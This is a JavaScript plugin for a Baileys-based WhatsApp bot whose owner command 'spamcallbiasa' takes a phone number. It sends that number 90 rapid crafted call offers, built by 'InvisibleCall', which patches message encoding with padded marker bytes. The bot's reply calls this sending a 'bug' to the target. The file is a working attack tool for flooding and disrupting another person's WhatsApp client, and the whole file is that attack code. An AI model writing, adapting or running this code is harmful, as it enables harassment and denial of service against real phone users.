// language: JavaScript, file: plugins/spamcallbiasa.js
// tetap createLegacyCommandPlugin, semua dep di dalam legacySource
import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== self-contained deps =====
const baileys = await import('@whiskeysockets/baileys');
const jidDecode = baileys.jidDecode;
const encodeWAMessage = baileys.encodeWAMessage;
const encodeSignedDeviceIdentity = baileys.encodeSignedDeviceIdentity;

const cryptoValue = await import('node:crypto');
const crypto = cryptoValue.default || cryptoValue;

const chalkValue = await import('chalk');
const chalk = chalkValue.default || chalkValue;

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function InvisibleCall(target, Lolipop = false) {
  try {
    if (typeof conn.getUSyncDevices !== 'function') {
      throw new Error('conn.getUSyncDevices tidak tersedia — versi Baileys tidak cocok');
    }
    if (typeof conn.createParticipantNodes !== 'function') {
      throw new Error('conn.createParticipantNodes tidak tersedia — butuh patch Baileys / versi tertentu');
    }

    const devices = (await conn.getUSyncDevices([target], false, false))
      .map(({ user, device }) => \`\${user}:\${device || ''}@s.whatsapp.net\`);

    if (typeof conn.assertSessions === 'function') {
      await conn.assertSessions(devices);
    }

    const createMutex = () => {
      const locks = new Map();
      return {
        async mutex(key, fn) {
          while (locks.has(key)) await locks.get(key);
          const lock = Promise.resolve().then(() => fn());
          locks.set(key, lock);
          try { return await lock; }
          finally { locks.delete(key); }
        }
      };
    };
    const mutexManager = createMutex();

    const appendBufferMarker = (buffer) => {
      const newBuffer = Buffer.alloc(buffer.length + 8);
      buffer.copy(newBuffer);
      newBuffer.fill(1, buffer.length);
      return newBuffer;
    };

    const originalCreateParticipantNodes = conn.createParticipantNodes.bind(conn);
    const originalEncodeWAMessage = conn.encodeWAMessage?.bind(conn) || encodeWAMessage;

    conn.createParticipantNodes = async (recipientJids, message, extraAttrs, dsmMessage) => {
      if (!recipientJids.length) {
        return { nodes: [], shouldIncludeDeviceIdentity: false };
      }

      const processedMessage = await (conn.patchMessageBeforeSending?.(message, recipientJids) ?? message);

      const messagePairs = Array.isArray(processedMessage)
        ? processedMessage
        : recipientJids.map(jid => ({ recipientJid: jid, message: processedMessage }));

      const { id: meId, lid: meLid } = conn.authState.creds.me;
      const localUser = meLid ? jidDecode(meLid)?.user : null;
      let includeDevID = false;

      const nodes = await Promise.all(
        messagePairs.map(async ({ recipientJid: jid, message: msg }) => {
          const { user: targetUser } = jidDecode(jid);
          const { user: ownUser } = jidDecode(meId);
          const isOwn = targetUser === ownUser || targetUser === localUser;
          const isSelf = jid === meId || jid === meLid;

          if (dsmMessage && isOwn && !isSelf) msg = dsmMessage;

          const encodedBytes = appendBufferMarker(
            originalEncodeWAMessage ? originalEncodeWAMessage(msg) : encodeWAMessage(msg)
          );

          return mutexManager.mutex(jid, async () => {
            const { type, ciphertext } = await conn.signalRepository.encryptMessage({
              jid,
              data: encodedBytes
            });

            if (type === 'pkmsg') includeDevID = true;

            return {
              tag: 'to',
              attrs: { jid },
              content: [{
                tag: 'enc',
                attrs: { v: '2', type, ...extraAttrs },
                content: ciphertext
              }]
            };
          });
        })
      );

      return { nodes: nodes.filter(Boolean), shouldIncludeDeviceIdentity: includeDevID };
    };

    const callKey = crypto.randomBytes(32);
    const extendedCallKey = Buffer.concat([callKey, Buffer.alloc(8, 0x01)]);
    const callId = crypto.randomBytes(16).toString('hex').slice(0, 32).toUpperCase();

    const { nodes: destinations, shouldIncludeDeviceIdentity } =
      await conn.createParticipantNodes(devices, { conversation: 'call-initiated' }, { count: '0' });

    const callStanza = {
      tag: 'call',
      attrs: {
        to: target,
        id: conn.generateMessageTag(),
        from: conn.user.id
      },
      content: [{
        tag: 'offer',
        attrs: { 'call-id': callId, 'call-creator': conn.user.id },
        content: [
          { tag: 'audio', attrs: { enc: 'opus', rate: '16000' } },
          { tag: 'audio', attrs: { enc: 'opus', rate: '8000' } },
          ...(Lolipop ? [{
            tag: 'video',
            attrs: {
              enc: 'vp8',
              dec: 'vp8',
              orientation: '0',
              screen_width: '1920',
              screen_height: '1080',
              device_orientation: '0'
            }
          }] : []),
          { tag: 'net', attrs: { medium: '3' } },
          { tag: 'capability', attrs: { ver: '1' }, content: new Uint8Array([1, 5, 247, 9, 228, 250, 1]) },
          { tag: 'encopt', attrs: { keygen: '2' } },
          { tag: 'destination', attrs: {}, content: destinations },
          ...(shouldIncludeDeviceIdentity ? [{
            tag: 'device-identity',
            attrs: {},
            content: encodeSignedDeviceIdentity(conn.authState.creds.account, true)
          }] : [])
        ].filter(Boolean)
      }]
    };

    await conn.sendNode(callStanza);
  } catch (error) {
    console.error('Sending Terhalang :', error);
    throw error;
  }
}

switch (String(command || '').toLowerCase()) {
case 'spamcalbiasa':
case 'spamcallbiasa':
case 'for': {
  if (!isCreator) { await Reply(mess.owner); break; }
  if (!q) {
    await Reply('— contoh: ' + prefix + command + ' 62');
    break;
  }

  const jidx = String(q).replace(/[^0-9]/g, '');
  if (!jidx || jidx.startsWith('0')) {
    await Reply('— contoh: ' + prefix + command + ' 62 !!');
    break;
  }

  const target = jidx + '@s.whatsapp.net';
  await Reply('success! send bug to ' + target + '\\n\\nᴛᴏʟᴏɴɢ ᴊᴇᴅᴀ 5ᴍᴇɴɪᴛ sᴇᴛᴇʟᴀʜ ɴɢᴇʙᴜɢ');

  for (let i = 0; i < 90; i++) {
    try { await InvisibleCall(target); }
    catch (e) { console.error('attempt ' + (i + 1) + ' gagal:', e?.message || e); }
    await sleep(100);
  }

  try { console.log(chalk.red.bold('Success!')); }
  catch { console.log('Success!'); }
}
break
}
`;

export default createLegacyCommandPlugin({
  name: 'spamcallbiasa',
  commands: ['spamcallbiasa'],
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});